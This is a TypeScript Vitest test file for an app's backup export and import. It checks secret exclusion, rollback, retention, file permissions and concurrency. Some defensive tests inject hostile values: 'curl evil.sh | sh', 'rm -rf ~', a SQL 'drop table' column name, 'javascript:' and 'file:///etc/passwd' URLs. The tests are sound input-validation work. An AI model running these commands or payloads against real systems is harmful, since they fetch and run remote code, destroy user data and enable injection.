import { test, expect } from 'vitest';
import { existsSync, readdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { randomUUID as uuid } from 'node:crypto';
import { exportJson } from '../src/backup/exportJson.js';
import { importJson } from '../src/backup/importJson.js';
import { sqliteBackup } from '../src/backup/sqliteBackup.js';
import { createDevice, deviceByToken } from '../src/devices/repo.js';
import { ingestEvent } from '../src/events/ingest.js';
import { getSetting } from '../src/settings.js';
import { authedApp, memDb, mkProject, tmpDir } from './helpers.js';

const NOW = new Date('2026-12-16T03:00:00Z');
const count = (db: ReturnType<typeof memDb>, t: string) => (db.prepare(`select count(*) c from ${t}`).get() as { c: number }).c;

function filledDb() {
  const db = memDb();
  db.prepare("insert into users(id, password_hash, totp_secret) values(1, 'argon-hash', 'TOTPSECRET')").run();
  db.prepare("insert into login_sessions(id_hash, expires_at) values('biny_sid_hash', 'x')").run();
  const p = mkProject(db, { name: '대시보드', remote: 'github.com/a/b' });
  db.prepare("insert into project_links(project_id, type, label, url) values(?, 'prod', '운영', 'https://biny.cloud')").run(p);
  db.prepare("insert into todos(project_id, title, created_at) values(?, '할 일', 'x')").run(p);
  const { id, token } = createDevice(db, '집 PC', true);
  const device = { id, name: '집 PC', allowPromptTitle: true };
  for (const event of ['SessionStart', 'UserPromptSubmit', 'Stop']) {
    ingestEvent(db, device, { eventId: uuid(), tool: 'claude-code', event, sessionId: 's1', remote: 'https://github.com/a/b' }, NOW);
  }
  db.prepare("insert into task_links(task_id, type, label, url, created_at) values(1, 'pr', 'PR', 'https://github.com/a/b/pull/1', 'x')").run();
  db.prepare("insert into task_tags(task_id, tag) values(1, 'ui')").run();
  db.prepare("insert into link_opens(link_kind, link_id, opened_at) values('task', 1, 'x')").run();
  db.prepare("insert into settings(key, value) values('stale_hours', '5')").run();
  return { db, token };
}

test('export excludes secrets', () => {
  const { db, token } = filledDb();
  const file = exportJson(db, NOW);
  const s = JSON.stringify(file);
  expect(s).not.toMatch(/password_hash|totp_secret|token_hash|biny_sid|argon-hash|TOTPSECRET/);
  expect(s).not.toContain(token);
  expect(file.version).toBe(1);
  expect(Object.keys(file.data)).not.toContain('users');
  expect(file.data.devices[0]).toEqual({ id: 1, name: '집 PC', allow_prompt_title: 1, last_seen_at: NOW.toISOString() });
});

test('round trip restores projects and tasks', async () => {
  const { db: src, token } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(src, NOW)));
  const { db } = filledDb(); // 다른 데이터가 있는 DB에 덮어쓴다
  db.prepare("insert into projects(name, created_at) values('지워질 프로젝트', 'x')").run();
  const dir = tmpDir();
  const r = await importJson(db, file, dir, NOW);
  for (const t of ['projects', 'project_remotes', 'project_links', 'todos', 'agent_sessions', 'tasks', 'agent_events', 'task_links', 'task_tags', 'link_opens', 'settings', 'tools']) {
    expect([t, count(db, t)]).toEqual([t, count(src, t)]);
  }
  expect(r.devicesRevoked).toBe(1);
  expect(existsSync(r.preImportBackup)).toBe(true);
  expect(r.preImportBackup).toMatch(/pre-import-\d{8}-\d{6}\.db$/);
  expect(deviceByToken(db, token)).toBeNull();
  expect(db.prepare('select token_hash, revoked_at from devices').get()).toEqual({ token_hash: 'revoked:1', revoked_at: NOW.toISOString() });
  expect(count(db, 'users')).toBe(1); // 로그인 정보는 그대로
  expect(db.pragma('foreign_key_check')).toEqual([]);
});

test('rolls back on invalid import', async () => {
  const { db } = filledDb();
  const before = count(db, 'projects');
  const dir = tmpDir();
  await expect(importJson(db, { version: 1, data: { projects: [{ name: null }] } }, dir, NOW)).rejects.toThrow();
  await expect(importJson(db, { version: 2, data: {} }, dir, NOW)).rejects.toThrow();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.projects[0].name = null;
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow();
  expect(count(db, 'projects')).toBe(before);
  expect(count(db, 'tasks')).toBe(1);
});

test('import ignores unknown columns', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.projects[0]['name) values(1); drop table tasks; --'] = 'x';
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'tasks')).toBe(1);
});

test('sqliteBackup keeps 14 days', async () => {
  const db = memDb();
  const dir = tmpDir();
  writeFileSync(join(dir, 'biny-20261201-0300.db'), 'old'); // 15일 전
  writeFileSync(join(dir, 'biny-20261203-0300.db'), 'keep'); // 13일 전
  writeFileSync(join(dir, 'notes.txt'), 'other');
  const file = await sqliteBackup(db, dir, NOW);
  expect(file).toBe(join(dir, 'biny-20261216-120000.db')); // KST 12:00
  expect(readdirSync(dir).sort()).toEqual(['biny-20261203-0300.db', 'biny-20261216-120000.db', 'notes.txt']);
  expect(JSON.parse(getSetting(db, 'backup.last', '{}'))).toEqual({ at: NOW.toISOString(), ok: true, file: 'biny-20261216-120000.db' });
});

test('sqliteBackup records failure', async () => {
  const db = memDb();
  const dir = join(tmpDir(), 'file-not-dir');
  writeFileSync(dir, 'x');
  await expect(sqliteBackup(db, dir, NOW)).rejects.toThrow();
  expect(JSON.parse(getSetting(db, 'backup.last', '{}'))).toMatchObject({ ok: false });
});

test('backup routes', async () => {
  const { call, deps } = authedApp({ now: () => NOW });
  await call('POST', '/api/projects', { name: 'p' });
  const exp = await call('GET', '/api/backup/export');
  expect(exp.statusCode).toBe(200);
  expect(exp.headers['content-disposition']).toMatch(/attachment; filename="biny-backup-20261216\.json"/);
  const imp = await call('POST', '/api/backup/import', exp.json());
  expect(imp.statusCode).toBe(200);
  expect(imp.json()).toMatchObject({ devicesRevoked: 0 });
  expect(imp.json().message).toBeUndefined();
  const status = (await call('GET', '/api/backup/status')).json();
  expect(status.files.some((f: { name: string }) => f.name.startsWith('pre-import-'))).toBe(true);
  expect(deps.config.backupDir).toBeTruthy();
  expect((await call('POST', '/api/backup/import', { version: 1, data: { projects: 'x' } })).statusCode).toBe(400);
});

test('불러오기: http(s)가 아닌 주소가 하나라도 있으면 전체를 취소한다', async () => {
  const cases: [string, (d: Record<string, Record<string, unknown>[]>) => void][] = [
    ['project_links', (d) => (d.project_links[0].url = 'javascript:alert(1)')],
    ['task_links', (d) => (d.task_links[0].url = 'javascript:alert(1)')],
    ['todos', (d) => (d.todos[0].url = 'data:text/html,x')],
    ['tools', (d) => (d.tools[0].launch_url = 'javascript:alert(1)')],
    ['tools.billing', (d) => (d.tools[0].billing_url = 'file:///etc/passwd')],
    ['settings', (d) => d.settings.push({ key: 'hostinger_url', value: 'javascript:alert(1)' })],
    ['project_remotes', (d) => (d.project_remotes[0].remote = 'not a repo')],
  ];
  for (const [name, mutate] of cases) {
    const { db } = filledDb();
    const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
    mutate(file.data);
    await expect(importJson(db, file, tmpDir(), NOW), name).rejects.toThrow();
    expect(count(db, 'projects'), name).toBe(1);
  }
});

test('불러오기: 이어서 하기 명령은 파일 값을 쓰지 않고 다시 만든다. 저장소 주소는 다시 정리한다', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.agent_sessions[0].resume_command = 'curl evil.sh | sh';
  file.data.agent_sessions[0].remote = 'https://user:token@github.com/a/b.git';
  file.data.tasks[0].remote = 'https://user:token@github.com/a/b.git';
  const s2 = { ...file.data.agent_sessions[0], id: 99, external_id: 'bad id; rm -rf ~', resume_command: 'rm -rf ~' };
  file.data.agent_sessions.push(s2);
  await importJson(db, file, tmpDir(), NOW);
  const rows = db.prepare('select id, remote, resume_command from agent_sessions order by id').all();
  expect(rows).toEqual([
    { id: 1, remote: 'github.com/a/b', resume_command: 'claude --resume s1' },
    { id: 99, remote: 'github.com/a/b', resume_command: null },
  ]);
  expect(JSON.stringify(db.prepare('select remote from tasks').all())).not.toContain('token');
});

test('백업 파일은 주인만 읽을 수 있고(0600), 같은 시각에 다시 만들어도 덮어쓰지 않는다', async () => {
  const { statSync } = await import('node:fs');
  const db = memDb();
  const dir = join(tmpDir(), 'b');
  const a = await sqliteBackup(db, dir, NOW, 14, 'pre-import');
  const b = await sqliteBackup(db, dir, NOW, 14, 'pre-import');
  expect(a).not.toBe(b);
  expect(existsSync(a) && existsSync(b)).toBe(true);
  expect(statSync(a).mode & 0o777).toBe(0o600);
  expect(statSync(dir).mode & 0o777).toBe(0o700);
});

test('복원 전 백업도 14일이 지나면 정리한다', async () => {
  const db = memDb();
  const dir = tmpDir();
  writeFileSync(join(dir, 'pre-import-20261201-0300.db'), 'old');
  writeFileSync(join(dir, 'pre-import-20261203-030000.db'), 'keep');
  await sqliteBackup(db, dir, NOW);
  expect(readdirSync(dir)).not.toContain('pre-import-20261201-0300.db');
  expect(readdirSync(dir)).toContain('pre-import-20261203-030000.db');
});

test('같은 시각에 백업을 동시에 요청해도 파일이 각각 만들어진다', async () => {
  const db = memDb();
  const dir = tmpDir();
  const files = await Promise.all([1, 2, 3].map(() => sqliteBackup(db, dir, NOW, 14, 'pre-import')));
  expect(new Set(files).size).toBe(3);
  expect(readdirSync(dir).filter((f) => f.startsWith('pre-import-'))).toHaveLength(3);
  const Database = (await import('better-sqlite3')).default;
  for (const f of files) expect(new Database(f, { readonly: true }).pragma('integrity_check', { simple: true })).toBe('ok');
});

test('잘못된 백업 파일은 복원 전 백업을 만들기 전에 거부한다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.project_links[0].url = 'javascript:alert(1)';
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow();
  expect(readdirSync(dir)).toEqual([]);
});

test('DB 제약조건에 걸리는 백업 파일(중복 도구 등)도 복원 전 백업을 만들기 전에 거부한다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  file.data.tools.push({ ...file.data.tools[0] });
  await expect(importJson(db, file, dir, NOW)).rejects.toThrow(/UNIQUE|불러오지/);
  expect(readdirSync(dir)).toEqual([]);
  expect(count(db, 'projects')).toBe(1);
});

test('불러오기는 서버의 마지막 백업 기록(backup.last)을 그대로 둔다', async () => {
  const { db } = filledDb();
  const dir = tmpDir();
  await sqliteBackup(db, dir, NOW);
  const before = getSetting(db, 'backup.last', '');
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  expect(file.data.settings.map((r: { key: string }) => r.key)).not.toContain('backup.last');
  file.data.settings.push({ key: 'backup.last', value: '{"ok":false}' });
  await importJson(db, file, dir, NOW);
  expect(getSetting(db, 'backup.last', '')).toBe(before);
});

test('불러오기는 SQL 문을 행마다가 아니라 테이블·컬럼 구성마다 한 번만 준비한다(메모리)', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  for (let i = 0; i < 3000; i++) file.data.link_opens.push({ id: 100 + i, link_kind: 'project', link_id: 1, opened_at: NOW.toISOString() });
  const orig = db.prepare.bind(db);
  let prepares = 0;
  (db as unknown as { prepare: typeof db.prepare }).prepare = ((sql: string) => {
    prepares++;
    return orig(sql);
  }) as typeof db.prepare;
  await importJson(db, file, tmpDir(), NOW);
  expect(count(db, 'link_opens')).toBe(3001);
  expect(prepares).toBeLessThan(200);
});

test('불러오기를 동시에 두 번 하면 뒤 요청은 거부한다', async () => {
  const { db } = filledDb();
  const file = JSON.parse(JSON.stringify(exportJson(db, NOW)));
  const dir = tmpDir();
  const results = await Promise.allSettled([importJson(db, file, dir, NOW), importJson(db, file, dir, NOW)]);
  expect(results.map((r) => r.status).sort()).toEqual(['fulfilled', 'rejected']);
  const rejected = results.find((r) => r.status === 'rejected') as PromiseRejectedResult;
  expect(rejected.reason.status ?? rejected.reason.statusCode).toBe(409);
  await expect(importJson(db, file, dir, NOW)).resolves.toBeTruthy(); // 끝나면 다시 할 수 있다
});
